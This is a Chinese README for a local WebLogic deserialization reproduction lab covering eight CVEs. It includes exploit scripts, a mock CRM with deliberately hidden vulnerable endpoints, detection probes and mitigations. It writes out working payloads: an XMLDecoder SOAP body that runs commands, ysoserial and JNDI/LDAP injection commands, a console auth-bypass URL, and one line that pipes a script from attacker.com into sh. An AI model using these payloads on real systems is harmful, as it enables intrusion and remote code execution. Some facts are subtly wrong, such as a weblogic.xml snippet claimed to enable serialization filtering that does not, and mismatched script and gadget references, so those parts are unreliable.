# WebLogic 反序列化漏洞复现环境

基于真实业务场景的 Oracle WebLogic 反序列化漏洞本地复现环境，覆盖 8 个 CVE，包含独立 Demo 模块、模拟企业 CRM 系统、漏洞利用脚本和 Docker 真实环境。

## 目录

- [漏洞概述](#漏洞概述)
- [环境架构](#环境架构)
- [快速开始](#快速开始)
- [模块说明](#模块说明)
- [漏洞复现步骤](#漏洞复现步骤)
  - [CVE-2017-10271: wls-wsat XMLDecoder RCE](#cve-2017-10271-wls-wsat-xmldecoder-rce)
  - [CVE-2017-3248: T3/RMI JRMP DGC 反序列化 RCE (CVE-2015-4852 绕过)](#cve-2017-3248-t3rmi-jrmp-dgc-反序列化-rce-cve-2015-4852-绕过)
  - [CVE-2019-2725: _async XMLDecoder RCE (补丁绕过)](#cve-2019-2725-_async-xmldecoder-rce-补丁绕过)
  - [CVE-2020-2555: Coherence T3 反序列化 RCE](#cve-2020-2555-coherence-t3-反序列化-rce)
  - [CVE-2020-14882/14883: Console 认证绕过 + RCE](#cve-2020-1488214883-console-认证绕过--rce)
  - [CVE-2023-21839: IIOP JNDI 注入 RCE](#cve-2023-21839-iiop-jndi-注入-rce)
- [检测方法](#检测方法)
- [防御建议](#防御建议)
- [参考资料](#参考资料)

---

## 漏洞概述

WebLogic 是 Oracle 公司出品的 Java EE 应用服务器，在企业级市场占有率极高。由于其架构复杂、协议众多（HTTP、T3、IIOP、JRMP），历史上曝出大量反序列化漏洞。

| CVE 编号 | 漏洞类型 | 影响版本 | CVSS | 认证要求 |
|----------|----------|----------|------|----------|
| CVE-2017-10271 | XMLDecoder 反序列化 | 10.3.6 / 12.1.3 / 12.2.1.0-2 | 9.8 | 无需认证 |
| CVE-2017-3506 | XMLDecoder 反序列化 | 10.3.6 / 12.1.3 / 12.2.1.0-2 | 9.8 | 无需认证 |
| CVE-2017-3248 | T3/RMI JRMP DGC 反序列化 | 10.3.6 / 12.1.3 / 12.2.1.0-1 | 9.8 | 无需认证 |
| CVE-2019-2725 | XMLDecoder 反序列化(绕过) | 10.3.6 / 12.1.3 | 9.8 | 无需认证 |
| CVE-2020-2555 | Coherence T3 反序列化 | 12.2.1.3-4 | 9.8 | 无需认证 |
| CVE-2020-14882 | Console 认证绕过 | 10.3.6 / 12.1.3 / 12.2.1.3-4 / 14.1.1 | 9.8 | 需要绕过 |
| CVE-2020-14883 | Console Handle RCE | 同上 | 9.8 | 配合 14882 |
| CVE-2023-21839 | IIOP JNDI 注入 | 12.2.1.3-4 / 14.1.1 | 9.8 | 无需认证 |

### 攻击链总结

```
攻击者                         WebLogic Server
  │                                │
  ├─ T3/HTTP 协议连接 ────────────>│
  │                                ├─ 接收不可信数据
  │                                ├─ 反序列化 / XMLDecoder / JNDI Lookup
  │                                ├─ Gadget Chain 触发
  │                                └─ Runtime.exec() → RCE
  │<──── 命令执行结果 ─────────────┤
```

## 环境架构

```
Weblogic/
├── README.md                         # 本文件
├── pom.xml                           # Maven 父 POM (多模块)
├── docker/
│   ├── docker-compose.yml            # Docker 真实 WebLogic 环境
│   └── .env.example
│
├── demo-cve-2017-10271/              # [端口 8081] XMLDecoder 反序列化 Demo
│   └── 模拟 wls-wsat SOAP 端点
│
├── demo-cve-2017-3248/               # [端口 8085] T3/RMI JRMP DGC 反序列化 Demo
│   ├── 模拟 T3 协议 + UnicastRef 反序列化
│   ├── 内置恶意 JRMP Listener (端口 1099)
│   └── 模拟 DGC dirty() 回调攻击链
│
├── demo-cve-2019-2725/               # [端口 8084] _async XMLDecoder Demo
│   └── 模拟 _async/AsyncResponseService 端点
│
├── demo-cve-2020-2555/               # [端口 8082] T3/Coherence 反序列化 Demo
│   └── 模拟 T3 协议 + HTTP 反序列化端点
│
├── demo-cve-2023-21839/              # [端口 8083] JNDI 注入 Demo
│   ├── 模拟 ForeignOpaqueReference 端点
│   ├── 内置恶意 LDAP 服务器 (端口 1389)
│   └── 内置恶意类文件托管
│
├── business-crm/                     # [端口 8080] 模拟企业 CRM 系统
│   ├── 客户管理 CRUD (正常业务)
│   ├── 订单管理 (正常业务)
│   ├── 报表模板引擎 (隐藏 XMLDecoder 漏洞)
│   ├── 数据同步服务 (隐藏反序列化漏洞)
│   └── LDAP 远程配置 (隐藏 JNDI 注入漏洞)
│
└── exploits/                         # Python 漏洞利用脚本
    ├── common.py                     # 公共模块 (Payload 生成/HTTP 封装)
    ├── cve-2017-10271.py
    ├── cve-2017-3248.py
    ├── cve-2019-2725.py
    ├── cve-2020-2555.py
    ├── cve-2020-14882.py
    └── cve-2023-21839.py
```

## 快速开始

### 环境要求

- **JDK 1.8** (必须为 Java 8，推荐 8u65-8u112，此版本区间 JNDI `trustURLCodeBase` 未受限)
- **Maven 3.6+**
- **Python 3.7+** (用于运行 exploit 脚本)
- **Docker** (可选，用于运行真实 WebLogic)

### 启动 Demo 环境（无需 Docker）

```bash
# 1. 编译所有模块
mvn clean package -DskipTests

# 2. 分别启动各 Demo (在不同终端窗口)

# 终端1: 企业 CRM 系统 (端口 8080)
mvn -pl business-crm spring-boot:run

# 终端2: CVE-2017-10271 Demo (端口 8081)
mvn -pl demo-cve-2017-10271 spring-boot:run

# 终端3: CVE-2020-2555 Demo (端口 8082)
mvn -pl demo-cve-2020-2555 spring-boot:run

# 终端4: CVE-2023-21839 Demo (端口 8083)
mvn -pl demo-cve-2023-21839 spring-boot:run

# 终端5: CVE-2019-2725 Demo (端口 8084)
mvn -pl demo-cve-2019-2725 spring-boot:run

# 终端6: CVE-2017-3248 Demo (端口 8085)
mvn -pl demo-cve-2017-3248 spring-boot:run
```

启动后访问：
- `http://127.0.0.1:8080/login` — CRM 登录页
- `http://127.0.0.1:8081/` — 企业 OA (wls-wsat)
- `http://127.0.0.1:8082/` — 交易监控 (T3)
- `http://127.0.0.1:8083/` — ESB 系统 (IIOP)
- `http://127.0.0.1:8084/` — 异步服务 (_async)
- `http://127.0.0.1:8085/` — 分布式事务 (JTA/T3)

### 启动 Docker 真实 WebLogic

```bash
cd docker

# 启动指定版本
docker-compose up -d weblogic-1036    # 10.3.6.0
docker-compose up -d weblogic-1213    # 12.1.3.0
docker-compose up -d weblogic-12213   # 12.2.1.3.0

# 等待 3-5 分钟让 WebLogic 完全启动
# 查看日志
docker-compose logs -f weblogic-1036
```

### 安装 Python 依赖

```bash
cd exploits
pip install -r requirements.txt
```

## 模块说明

### demo-cve-2017-10271 — XMLDecoder 反序列化 Demo

模拟 Weblogic wls-wsat 组件的脆弱行为。

| 端点 | 方法 | 说明 |
|------|------|------|
| `/` | GET | 企业 OA 首页 |
| `/admin/reports` | GET | 报表管理页面 |
| `/wls-wsat/CoordinatorPortType` | POST | 脆弱 SOAP 端点 |
| `/wls-wsat/CoordinatorPortTypeV11` | POST | 脆弱 SOAP 端点 |
| `/wls-wsat/RegistrationPortTypeRPC` | POST | 脆弱 SOAP 端点 |

核心技术点：
- `java.beans.XMLDecoder` 解析用户可控的 XML 输入
- XML 中的 `<object>` 标签可实例化 `ProcessBuilder` 执行系统命令
- 模拟了 Weblogic 中 `WorkContextXmlInputAdapter` 的解析行为

n### demo-cve-2017-3248 — T3/RMI JRMP DGC 反序列化 Demo

模拟 WebLogic T3 协议中 UnicastRef 反序列化触发的 JRMP DGC 回调漏洞.
本 Demo 内置恶意 JRMP Listener (端口 1099) 和 T3 服务器 (端口 7001).

| 端点 | 方法 | 说明 |
|------|------|------|
| `7001` (TCP) | T3 | T3 协议服务器, 反序列化 UnicastRef |
| `1099` (TCP) | JRMP | 恶意 JRMP Listener (模拟攻击者) |
| `/trigger` | GET | 反序列化触发端点 (Base64 payload) |
| `/deserialize` | POST | HTTP 反序列化接口 |
| `/t3/send` | POST | 向 T3 服务器发送 payload |

核心技术点：
- `ObjectInputStream.readObject()` 反序列化 UnicastRef
- UnicastRef 反序列化时自动发起 JRMP DGC dirty() 回调
- DGC 反序列化发生在 filter 设置之前, 绕过 CVE-2015-4852 黑名单
- 恶意 JRMP Listener 返回包含 CommonsCollections 攻击链的 Lease
- Commons Collections 3.2.1 作为 gadget chain 依赖
### demo-cve-2020-2555 — T3 协议反序列化 Demo

| 端点 | 方法 | 说明 |
|------|------|------|
| `7001` (TCP) | T3 | TCP 服务器，直接反序列化 Java 对象 |
| `/bea_wls_internal/deserialize` | POST | HTTP 接口，接收 Base64 编码序列化数据 |
| `/t3/send` | POST | HTTP 转 T3 发送接口 |

核心技术点：
- `java.io.ObjectInputStream.readObject()` 反序列化不可信数据
- Commons Collections 3.2.1 作为 gadget chain 依赖
- 模拟 Weblogic T3 协议的 `InboundMsgAbbrev.readObject()` 行为

### demo-cve-2023-21839 — JNDI 注入 Demo

| 端点 | 方法 | 说明 |
|------|------|------|
| `1389` (TCP) | LDAP | 内置恶意 LDAP 服务器 |
| `/iiop/lookup` | GET | JNDI 查找接口 (模拟 ForeignOpaqueReference) |
| `/iiop/resolve` | POST | IIOP 消息解析接口 |
| `/class/Exploit.class` | GET | 恶意类文件托管 |

核心技术点：
- `javax.naming.InitialContext.lookup()` 接受用户可控的 LDAP URL
- 恶意 LDAP 服务器返回 `javaCodeBase` 指向远程类文件
- 受害 JVM 加载并实例化远程类，构造函数触发 RCE
- Java 8u121 之前的 `trustURLCodeBase` 默认为 true

### business-crm — 企业 CRM 系统

模拟真实业务系统，包含正常功能和隐藏的脆弱端点。

| 功能模块 | 端点 | 说明 |
|----------|------|------|
| 登录系统 | `/login`, `/dashboard` | 正常登录页面 |
| 客户管理 | `/api/customers` (CRUD) | 正常 REST API |
| 订单管理 | `/api/orders` | 正常 REST API |
| 报表模板 | `/api/reports/template` | **隐藏 XMLDecoder 漏洞** |
| 数据同步 | `/api/data/sync` | **隐藏反序列化漏洞** |
| 远程配置 | `/api/system/test-ldap` | **隐藏 JNDI 注入漏洞** |

## 漏洞复现步骤

### CVE-2017-10271: wls-wsat XMLDecoder RCE

#### 漏洞原理

WebLogic wls-wsat 组件的 `CoordinatorPortType` 等端点接收 SOAP 消息后，
使用 `XMLDecoder` 解析 `<work:WorkContext>` 中的 XML 内容。
XMLDecoder 支持通过 `<object>` 和 `<void>` 标签实例化任意 Java 类。

攻击 Payload 通过 `<object class="java.lang.ProcessBuilder">` 配合
`<void method="start">` 执行系统命令。

#### 复现步骤

**方式 A: 使用 Python 脚本（本地 Demo）**

```bash
# 1. 启动 Demo
mvn -pl demo-cve-2017-10271 spring-boot:run

# 2. 执行漏洞利用
cd exploits
python cve-2017-10271.py -t http://127.0.0.1:8081 -c "calc.exe"

# 3. 查看 Payload (dry-run)
python cve-2017-10271.py -t http://127.0.0.1:8081 -c "notepad.exe" --dry-run
```

**方式 B: 使用 curl 手动测试**

```bash
# 直接发送 XML Payload
curl -X POST http://127.0.0.1:8081/wls-wsat/CoordinatorPortType \
  -H "Content-Type: text/xml;charset=UTF-8" \
  -d '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
    <soapenv:Header>
      <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
        <java>
          <object class="java.lang.ProcessBuilder">
            <array class="java.lang.String" length="3">
              <void index="0"><string>cmd</string></void>
              <void index="1"><string>/c</string></void>
              <void index="2"><string>calc.exe</string></void>
            </array>
            <void method="start"/>
          </object>
        </java>
      </work:WorkContext>
    </soapenv:Header>
    <soapenv:Body/>
  </soapenv:Envelope>'
```

**方式 C: 针对 Docker 真实 WebLogic**

```bash
python cve-2017-10271.py -t http://127.0.0.1:7001 -c "touch /tmp/pwned"
```

#### 代码关键点

`WlsWsatController.java:56` — 脆弱代码：
```java
XMLDecoder decoder = new XMLDecoder(new ByteArrayInputStream(workContext.getBytes()));
Object result = decoder.readObject(); // 任意类实例化 + 方法调用
```

XMLDecoder 解析 `<object class="java.lang.ProcessBuilder">` 时会：
1. 调用 `ProcessBuilder.class.newInstance()` 创建实例
2. 解析 `<array>` 设置构造参数
3. 解析 `<void method="start">` 调用 `ProcessBuilder.start()`
4. 命令被执行

n### CVE-2017-3248: T3/RMI JRMP DGC 反序列化 RCE (CVE-2015-4852 绕过)

#### 漏洞原理

WebLogic 对 CVE-2015-4852 的修复采用了黑名单过滤机制, 但 **DGC (Distributed Garbage Collection)** 层的反序列化发生在 filter 设置之前, 导致黑名单在 DGC 回调路径上完全失效.

攻击者通过 T3 协议发送序列化的 `sun.rmi.server.UnicastRef` 对象. UnicastRef 在反序列化时 (`readExternal`) 内部 `LiveRef` 会自动向远端发起 **JRMP DGC `dirty()`** 调用. 如果远端是一个恶意 JRMP Listener, 它可以返回包含 CommonsCollections gadget chain 的 `Lease` 对象, 受害服务器反序列化 Lease 时触发 RCE.

```
Attacker                    Victim WebLogic Server
  │                              │
  ├─ T3 发送 UnicastRef ───────>│
  │   (序列化对象, 内含 JRMP      │
  │    回调地址)                  │
  │                              ├─ T3 InboundMsgAbbrev.readObject()
  │                              ├─ UnicastRef.readExternal()
  │                              ├─ LiveRef 自动发起 JRMP 连接 ──>│
  │                              │                              │
  │   <─── DGC dirty() 回调 ────┤                              │
  │                              │                              │
  │   恶意 JRMP Listener (1099)   │                              │
  │   ├─ 接收 dirty() 请求       │                              │
  │   └─ 返回恶意 Lease ────────>│                              │
  │      (CommonsCollections      │                              │
  │       gadget chain)           │                              │
  │                              ├─ DGC 层反序列化 Lease         │
  │                              ├─ BadAttributeValueExpException
  │                              ├─ TiedMapEntry → LazyMap       │
  │                              ├─ ChainedTransformer           │
  │                              └─ Runtime.exec() → RCE!!!     │
```

#### 与 CVE-2015-4852 的关系

- **CVE-2015-4852**: WebLogic T3 反序列化漏洞 (原始), 通过黑名单防御
- **CVE-2017-3248**: 利用 DGC 回调路径绕过黑名单

DGC 的反序列化发生在 `InboundMsgAbbrev.readObject()` 的处理流程中, 此时 `weblogic.oif.serialFilter` 还未生效, 因此黑名单机制无法阻止 DGC 层的恶意反序列化.

#### 复现步骤

**方式 A: 本地 Demo (推荐)**

```bash
# 1. 启动 Demo (自动启动 T3 服务器 + JRMP Listener)
mvn -pl demo-cve-2017-3248 spring-boot:run

# 2. 触发漏洞 (Demo 内置完整的攻击链)
curl "http://127.0.0.1:8085/trigger"

# 3. 或通过 T3 端口发送 payload
curl -X POST "http://127.0.0.1:8085/t3/send" \n  -H "Content-Type: application/octet-stream"

# 4. 观察结果: calc.exe 弹出 (Windows) 或命令执行
```

**方式 B: 使用 Python 脚本**

```bash
cd exploits
python cve-2017-3248.py -t http://127.0.0.1:8085

# 仅查看攻击流程
python cve-2017-3248.py -t http://127.0.0.1:8085 --dry-run
```

**方式 C: 针对 Docker 真实 WebLogic**

```bash
# 1. 启动恶意 JRMP Listener (使用 ysoserial)
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 "calc.exe"

# 2. 发送 UnicastRef payload (通过 T3 协议)
java -jar ysoserial.jar JRMPClient 127.0.0.1:1099 > payload.bin
python cve-2020-2555.py -t 127.0.0.1:7001 -p payload.bin
```

#### 关键 Gadget Chain

```
UnicastRef.readExternal()
  └─ LiveRef.read()
      └─ DGCClient.registerRefs() → dirty()
          └─ 反序列化恶意 Lease (blacklist bypass!)
              └─ BadAttributeValueExpException.readObject()
                  └─ TiedMapEntry.toString()
                      └─ LazyMap.get()
                          └─ ChainedTransformer.transform()
                              └─ InvokerTransformer.transform()
                                  └─ Runtime.exec()
```

#### 补丁信息

- Oracle January 2017 Critical Patch Update (CPU)
- 受影响版本: 10.3.6.0, 12.1.3.0, 12.2.1.0, 12.2.1.1
- 修复版本: 10.3.6.0.170117, 12.1.3.0.170117, 12.2.1.1.170117
### CVE-2019-2725: _async XMLDecoder RCE (补丁绕过)

#### 漏洞原理

2017 年 Oracle 修复了 wls-wsat 的 XMLDecoder 漏洞，但遗漏了 `_async` 组件。
`_async/AsyncResponseService` 使用相同的 XMLDecoder 解析逻辑，攻击方式完全一致。

#### 复现步骤

```bash
# 1. 启动 Demo
mvn -pl demo-cve-2019-2725 spring-boot:run

# 2. 执行漏洞利用
python cve-2019-2725.py -t http://127.0.0.1:8084 -c "calc.exe"

# 或在真实环境
python cve-2019-2725.py -t http://127.0.0.1:7001 -c "calc.exe"
```

#### 两种 Payload 格式

Format A — WorkContext 在 SOAP Header (与 CVE-2017-10271 相同)
Format B — Java 标签直接在 SOAP Body 中

### CVE-2020-2555: Coherence T3 反序列化 RCE

#### 漏洞原理

WebLogic T3 协议接收序列化的 Java 对象后直接反序列化。Oracle Coherence 库中的
`com.tangosol.util.extractor.UniversalExtractor` 和 `com.tangosol.util.filter.LimitFilter`
构成 gadget chain，反序列化时触发任意方法调用。

#### 复现步骤

**本地 Demo**

```bash
# 1. 启动 Demo (包含 T3 服务器和 HTTP 端点)
mvn -pl demo-cve-2020-2555 spring-boot:run

# 2. 生成 ysoserial Payload
# 下载: https://github.com/frohoff/ysoserial/releases
java -jar ysoserial.jar CommonsCollections1 "calc.exe" > /tmp/payload.bin

# 3. 通过 HTTP 发送
python cve-2020-2555.py -t http://127.0.0.1:8082 --http -p /tmp/payload.bin

# 4. 通过 T3 协议发送
python cve-2020-2555.py -t 127.0.0.1:7001 -p /tmp/payload.bin
```

**Docker 真实环境**

```bash
# 使用 ysoserial 生成 Coherence gadget chain
java -jar ysoserial.jar C3P0 "curl http://attacker.com/shell.sh|sh" > /tmp/payload.bin

# 发送到真实 Weblogic T3 端口
python cve-2020-2555.py -t 127.0.0.1:9001 -p /tmp/payload.bin
```

#### 关键 Gadget Chain 分析

```
T3 协议接收序列化对象
  └─ ObjectInputStream.readObject()
      └─ BadAttributeValueExpException.readObject()
          └─ LimitFilter.toString()
              └─ UniversalExtractor.extract()
                  └─ Method.invoke() → Runtime.exec()
```

### CVE-2020-14882/14883: Console 认证绕过 + RCE

#### 漏洞原理

CVE-2020-14882: WebLogic Console 存在路径遍历缺陷，通过 URL 二次编码
`%252E%252E%252F` (即 `../` 的二次编码) 可绕过认证访问后台。

CVE-2020-14883: Console 的 `handle` 参数可用于调用任意类方法，
配合 `com.tangosol.coherence.mvel2.sh.ShellSession` 或
`com.bea.core.repackaged.springframework.context.support.FileSystemXmlApplicationContext`
实现 RCE。

#### 复现步骤

```bash
# 1. 检测认证绕过
python cve-2020-14882.py -t http://127.0.0.1:7001 --check-only

# 2. 执行 RCE
python cve-2020-14882.py -t http://127.0.0.1:7001 -c "calc.exe"
```

手工验证：
```bash
# 测试认证绕过
curl -v "http://127.0.0.1:7001/console/images/%252E%252E%252Fconsole.portal"

# 如果返回 200 (而非 302 重定向到登录页), 则存在漏洞
```

### CVE-2023-21839: IIOP JNDI 注入 RCE

#### 漏洞原理

WebLogic 处理 IIOP 协议时，`ForeignOpaqueReference.getReferent()` 方法
会使用远端传入的 JNDI URL 进行查找。攻击者精心构造 IIOP 消息，使服务端
向恶意 LDAP 服务器发起 JNDI Lookup。

恶意 LDAP 服务器返回一个 `Reference` 对象，指向攻击者 HTTP 服务器上的恶意类。
服务端加载并实例化该类，触发 RCE。

#### 复现步骤

```bash
# 1. 启动 Demo (自动启动内嵌 LDAP 服务器和恶意类托管)
mvn -pl demo-cve-2023-21839 spring-boot:run

# 2. 触发 JNDI 注入
curl "http://127.0.0.1:8083/iiop/lookup?url=ldap://127.0.0.1:1389/Exploit"

# 或使用 Python 脚本
python cve-2023-21839.py -t http://127.0.0.1:8083 --demo

# 3. 观察结果: calc.exe 弹出 (Windows) 或 命令执行
```

#### 完整攻击流程

```
1. 攻击者启动恶意 LDAP 服务器 (Demo 内嵌, 端口 1389)
2. 攻击者托管恶意 Exploit.class (Demo 内嵌, /class/Exploit.class)
3. 攻击者发送 JNDI URL: ldap://127.0.0.1:1389/Exploit
4. 服务端连接 LDAP, 获取 Reference:
   - javaClassName: Exploit
   - javaCodeBase: http://127.0.0.1:8083/
5. 服务端从 HTTP 下载 Exploit.class
6. 服务端实例化 Exploit → 构造函数执行 calc.exe
```

#### 利用条件

| Java 版本 | trustURLCodeBase | JNDI 注入可利用? |
|-----------|-----------------|-----------------|
| < 8u121 | true (默认) | 是 (直接利用) |
| 8u121 - 8u191 | false (默认) | 需要绕过 (如利用本地 Classpath 中的 Factory) |
| >= 8u191 | false (默认) | 需要 JDK 新绕过技术 |

## 检测方法

### 网络层检测

```bash
# 检测 wls-wsat 端点
curl -s -o /dev/null -w "%{http_code}" \
  http://target:7001/wls-wsat/CoordinatorPortType

# 检测 _async 端点
curl -s -o /dev/null -w "%{http_code}" \
  http://target:7001/_async/AsyncResponseService

# 检测 T3 协议 (bypass 探测)
echo "t3 12.2.1\nAS:255\nHL:19\n\n" | nc target 7001

# 检测 Console 认证绕过
curl -s -o /dev/null -w "%{http_code}" \
  "http://target:7001/console/images/%252E%252E%252Fconsole.portal"
```

### 日志监控

关注以下特征的日志：

```
# CVE-2017-10271 攻击尝试
/work:WorkContext
java.lang.ProcessBuilder

# CVE-2020-2555 反序列化尝试
com.tangosol.util.extractor.UniversalExtractor
com.tangosol.util.filter.LimitFilter

# CVE-2023-21839 JNDI 注入
ForeignOpaqueReference
ldap:// (异常外部连接)
```

### 工具扫描

- **Nmap NSE**: `nmap -p 7001 --script weblogic-* target`
- **Nuclei**: `nuclei -t weblogic/ -u http://target:7001`
- **weblogicScanner**: `python ws.py -t target`

## 防御建议

### 紧急修复

1. **升级 WebLogic 至最新补丁版本**
   - CVE-2017-10271: 安装 2017年10月 CPU (Critical Patch Update)
   - CVE-2019-2725: 安装 2019年4月 CPU
   - CVE-2020-2555: 安装 2020年4月 CPU
   - CVE-2023-21839: 安装 2023年4月 CPU

2. **临时缓解 (无法立即升级时)**

   ```bash
   # 删除 wls-wsat 组件 (如果业务不需要分布式事务)
   rm -rf $WL_HOME/server/lib/wls-wsat.war
   rm -rf $WL_HOME/server/lib/bea_wls_internal.jar
   
   # 删除 _async 组件
   rm -rf $WL_HOME/server/lib/bea_wls9_async_response.war
   ```

3. **启用序列化过滤**

   在 `weblogic.xml` 中添加：
   ```xml
   <weblogic-web-app>
     <container-descriptor>
       <prefer-application-packages>
         <package-name>javax.faces.*</package-name>
       </prefer-application-packages>
     </container-descriptor>
   </weblogic-web-app>
   ```

   配置 JEP 290 过滤器:
   ```bash
   # 在启动脚本中添加
   -Dweblogic.oif.serialFilterMode=force
   -Dweblogic.oif.serialFilterScope=weblogic
   -Dweblogic.oif.serialFilterMaxDepth=10
   ```

4. **网络层防护**
   - 限制 T3 协议访问来源 IP (仅允许集群节点)
   - 在反向代理层阻断 `/wls-wsat/`, `/_async/`, `/bea_wls_internal/` 路径
   - 管理控制台仅监听内网地址

5. **JNDI 安全加固**
   ```bash
   # Java 8u121+ (禁用远程 codebase)
   -Dcom.sun.jndi.ldap.object.trustURLCodebase=false
   -Dcom.sun.jndi.cosnaming.object.trustURLCodebase=false
   ```

## 参考资料

- [Oracle Critical Patch Updates](https://www.oracle.com/security-alerts/)
- [CVE-2017-10271 NVD](https://nvd.nist.gov/vuln/detail/CVE-2017-10271)
- [CVE-2020-2555 NVD](https://nvd.nist.gov/vuln/detail/CVE-2020-2555)
- [CVE-2023-21839 NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-21839)
- [ysoserial — Java 反序列化 Payload 生成工具](https://github.com/frohoff/ysoserial)
- [marshalsec — JNDI 注入利用工具](https://github.com/mbechler/marshalsec)
- [Java 反序列化漏洞深究 (OWASP)](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)

---

**免责声明**: 本项目仅用于安全研究和授权测试。使用者需对自身行为负责，不得在未授权系统上进行测试。
